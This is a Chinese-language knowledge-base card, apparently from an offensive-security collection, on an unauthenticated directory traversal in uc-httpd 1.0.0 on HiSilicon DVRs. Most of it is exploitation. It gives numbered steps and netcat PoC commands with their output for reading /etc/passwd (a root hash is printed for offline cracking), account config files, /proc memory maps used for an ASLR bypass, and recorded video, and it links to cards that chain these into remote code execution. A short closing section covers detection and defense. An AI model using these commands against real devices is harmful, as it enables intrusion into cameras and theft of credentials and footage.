---
id: iot-hisilicon-dvr-uc-httpd-directory-traversal-arbitrary-read
title: HiSilicon DVR uc-httpd 目录遍历（GET ../../etc/passwd）：任意文件读取与目录列表，可读 /etc/passwd、/mnt/mtd 配置、录制视频与 /proc
type: scenario
domain: iot
path: iot
technique: hisilicon-uc-httpd-directory-traversal-arbitrary-read
tags:
- iot
- dvr
- hisilicon
- uc-httpd
- path-traversal
- arbitrary-file-read
- directory-listing
- firmware
- proc
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:44:45+08:00'
  notes: 已对照原文全文核对：GET ../../etc/passwd 返回 passwd 行、GET ../../etc 目录列表回显 Index of /mnt/web/../../etc、/proc/610/cmdline 返回 /var/Sofia、可读 /mnt/mtd/Config 与录制视频等均与原文一致；原文无受影响版本与 CVE 编号。
url: /docs/iot/iot-hisilicon-dvr-uc-httpd-directory-traversal-arbitrary-read/
draft: false
kb_aliases:
- uc-httpd 目录遍历
- HiSilicon DVR 任意文件读取
- Sofia 路径穿越
- GET ../../etc/passwd
- Hi3520d 目录遍历
---

## 一句话结论

uc-httpd 1.0.0 把 GET 请求行里的路径直接拼到 Web 根 `/mnt/web/` 之后再映射到文件，未过滤 `../`：`GET ../../etc/passwd HTTP` 可读任意文件，`GET ../../etc HTTP` 还会返回带 `<H1>Index of /mnt/web/../../etc</H1>` 的目录列表；未认证即可读 `/etc/passwd` 哈希、`/mnt/mtd/Config` 账户数据、磁盘上的录制视频以及 `/proc/<pid>/*`（cmdline、smaps）。

## 原理

- **Web 根与拼接**：目录列表回显 `Index of /mnt/web/../../etc`，说明请求路径被简单拼在 `/mnt/web/` 后且没有规范化/越界校验，`../` 可一路穿越到根文件系统。
- **目录列表也开着**：`GET ../../etc` 直接返回 HTML 目录清单（每项一个 `<a href>`），可对任意可读目录枚举文件名；即使不知道文件名也能继续深入。
- **可读到的关键文件**：
  - `/etc/passwd`：root 的 DES 哈希（`root:absxcfbgXtb3o:...`），可继续离线破解；
  - `/mnt/mtd/Config/Account1`：应用账户密码哈希（与“哈希当口令”的认证缺陷衔接）；
  - `/proc` 与 `/proc/<pid>/cmdline`：枚举进程并找到 `/var/Sofia` 的 PID；
  - `/proc/<pid>/smaps`：内存映射（栈区基址），是绕过 ASLR 的泄漏源；
  - 若设备带硬盘，可直接目录列表并下载录制的视频文件。
- **未认证**：原文发送的穿越请求不带任何 Cookie/凭据即返回 200 内容。

## 触发条件

- 目标 80/tcp 为 uc-httpd 1.0.0（HiSilicon Sofia 固件 DVR/NVR，hi3520d）。
- 攻击者能访问 80/tcp（此类设备常被映射到公网）。
- Web 根为文件系统内路径（原文为 `/mnt/web`），且路径未做规范化校验。

## 利用步骤

1. 验证穿越：`echo -ne 'GET ../../etc/passwd HTTP' | nc <ip> 80`，应返回 200 与 `root:...` 行。
2. 列目录：`GET ../../etc HTTP`，从 `<H1>Index of /mnt/web/../../etc</H1>` 及其链接继续枚举。
3. 读配置与进程：`GET ../../proc` 列 PID → `GET ../../proc/<pid>/cmdline` 确认 `/var/Sofia` → `GET ../../proc/<pid>/smaps`（接 ASLR 绕过卡）。
4. 读 `/mnt/mtd/Config/Account1` 取账户哈希、读 `/etc/passwd` 取 root 哈希。
5. 有硬盘时在文件系统中定位录制视频目录并直接下载。

## PoC

```
echo -ne 'GET ../../etc/passwd HTTP' | nc 192.168.88.127 80
# HTTP/1.0 200 OK
# Content-type: text/plain
# Server: uc-httpd 1.0.0
#
# root:absxcfbgXtb3o:0:0:root:/:/bin/sh

echo -ne 'GET ../../etc HTTP' | nc 192.168.88.127 80
# <H1>Index of /mnt/web/../../etc</H1>
# <p><a href="//mnt/web/../../etc/passwd">passwd</a></p> ...

echo -ne 'GET ../../proc/610/cmdline HTTP' | nc 192.168.88.127 80
# /var/Sofia
```

## 变体与关联

- 直接衔接：[[iot-hisilicon-dvr-proc-pid-smaps-stack-leak-aslr-bypass]]（smaps 泄漏栈基址绕 ASLR）、[[iot-hisilicon-dvr-uc-httpd-get-path-stack-overflow-arm-shellcode]]（配合栈溢出 RCE）。
- 同固件其他卡：[[iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9]]、[[iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511]]（`/etc/passwd` 哈希来源）。
- 变体：目录列表本身可用于枚举任意目录；穿越还可用编码形式（原文仅展示明文 `../`）。

## 检测与防御

- 检测：80/tcp 访问日志含 `../`（或 URL 编码形式）的 URI；对 `/proc`、`/etc/passwd`、`/mnt/mtd` 的异常读取请求。
- 防御：对请求路径做规范化并强制限制在 Web 根内（拒绝含 `..` 的段，或 realpath 后前缀校验）；关闭目录列表；最小化 Web 根与权限；厂商无补丁时网络隔离/替换设备。
